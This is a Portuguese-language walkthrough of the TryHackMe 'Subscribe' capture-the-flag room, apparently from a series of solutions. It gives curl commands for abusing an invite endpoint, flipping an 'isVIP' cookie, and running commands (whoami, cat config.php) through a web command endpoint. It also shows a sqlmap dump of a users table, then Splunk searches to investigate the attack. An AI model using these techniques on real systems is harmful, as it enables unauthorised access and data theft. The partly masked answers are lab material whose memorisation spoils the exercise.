# Subscribe

Sala: [TryHack3M: Subscribe](https://tryhackme.com/room/subscribe)

Inicie a **Lab Machine** e conecte uma AttackBox ou uma máquina própria à VPN. O objetivo é reativar o cadastro e investigar o ataque nos registros do Splunk. Substitua o endereço abaixo pelo IP mostrado na sua sala:

```bash
export IP=<IP_DA_SALA>
nmap -Pn -sT -sV -p22,80,8000,8089,40009 "$IP"
```

## Recuperar o convite e a conta de visitante

Abra a página principal e a tela `/sign_up.php`. O JavaScript `/js/invite.js` mostra que o código de convite é pedido por POST a `/inviteCode1337HM.php` quando o domínio é `capture3millionsubscribers.thm`. Faça a requisição com esse `Host`, `Origin` e `Referer`:

```bash
curl -s "http://$IP/js/invite.js"
curl -s -X POST "http://$IP/inviteCode1337HM.php" \
  -H 'Host: capture3millionsubscribers.thm' \
  -H 'Origin: http://capture3millionsubscribers.thm' \
  -H 'Referer: http://capture3millionsubscribers.thm/sign_up.php'
```

Use o código retornado em `/sign_up.php`. A resposta exibe as credenciais da conta `guest@hackme.thm`. Guarde a senha para entrar em `/login.php`.

Resposta do convite:

`Vk...`

Resposta da senha:

`wed...`

## Encontrar o token e restaurar o cadastro

Depois do login, o servidor define o cookie `isVIP=false`. A aplicação usa esse valor para controlar o acesso à sala de treinamento avançado. Altere-o para `true` apenas na sua sessão de teste e visite `/advanced_red_teaming.php`. O código da página revela um iframe apontando para `/BBF813FA941496FCE961EBA46D754FF3.php`. Seu terminal envia comandos ao endpoint `/run_machine_hackme.php`.

Execute primeiro `whoami` e `ls`, depois leia `config.php`:

```bash
curl -sG "http://$IP/run_machine_hackme.php" \
  -H 'Host: hackme.thm' --data-urlencode 'command=whoami'
curl -sG "http://$IP/run_machine_hackme.php" \
  -H 'Host: hackme.thm' --data-urlencode 'command=ls'
curl -sG "http://$IP/run_machine_hackme.php" \
  -H 'Host: hackme.thm' --data-urlencode 'command=cat config.php'
```

O arquivo informa o token e o endereço do painel administrativo na porta 40009. Acesse `/public/html/login.php` nesse serviço e envie o token no formulário. A segunda tela usa `/api/login.php` para autenticar o administrador. Teste a entrada `username` para SQL injection e enumere a tabela `users` do banco `hackme` com `sqlmap`. Uma requisição de exemplo para salvar em `login.req`:

```http
POST /api/login.php HTTP/1.1
Host: admin1337special.hackme.thm:40009
Content-Type: application/json

{"username":"admin","password":"test"}
```

Associe `admin1337special.hackme.thm` ao IP da sala em `/etc/hosts` e execute:

```bash
sqlmap -r login.req -p username --batch -D hackme -T users --dump
```

Entre no painel com a conta `admin` recuperada. Em **Manage Registrations**, selecione **Sign up** e clique em **Set Options**. Ao voltar à página principal, o redirecionamento para `fireworks10123123bb11210231/index.php` mostra a flag.

Resposta do token:

`ACC...`

Resposta da flag:

`TryHack3M{...}`

## Investigar o ataque no Splunk

Abra `http://<IP_DA_SALA>:8000`, entre com as credenciais fornecidas na tarefa e ajuste o período para **All time**. Estas buscas SPL revelam, respectivamente, o volume total, os agentes HTTP, o IP associado ao `sqlmap` e a quantidade de eventos desse IP:

```spl
index=* | stats count
index=* | stats count by user_agent
index=* user_agent="sqlmap/1.2.4#stable (http://sqlmap.org)" | stats count by source_ip
index=* source_ip="<IP_ENCONTRADO>" | stats count
```

Inspecione também os eventos do IP, especialmente as requisições de login e os campos com o payload SQL. O nome da tabela consultada pelo invasor aparece na consulta extraída dos registros; não confunda essa tabela com a tabela `users` do banco administrativo usada na recuperação do painel.

```spl
index=* source_ip="<IP_ENCONTRADO>" | table _time uri _raw
```

Resposta do total de logs:

`##### (número inteiro)`

Resposta da ferramenta:

`sql...`

Resposta dos eventos de ataque:

`### (número inteiro)`

Resposta do IP:

`##.##.###.## (IPv4)`

Resposta dos eventos do IP:

`### (número inteiro)`

Resposta da tabela:

`Try...`

[Voltar à série](README.md)
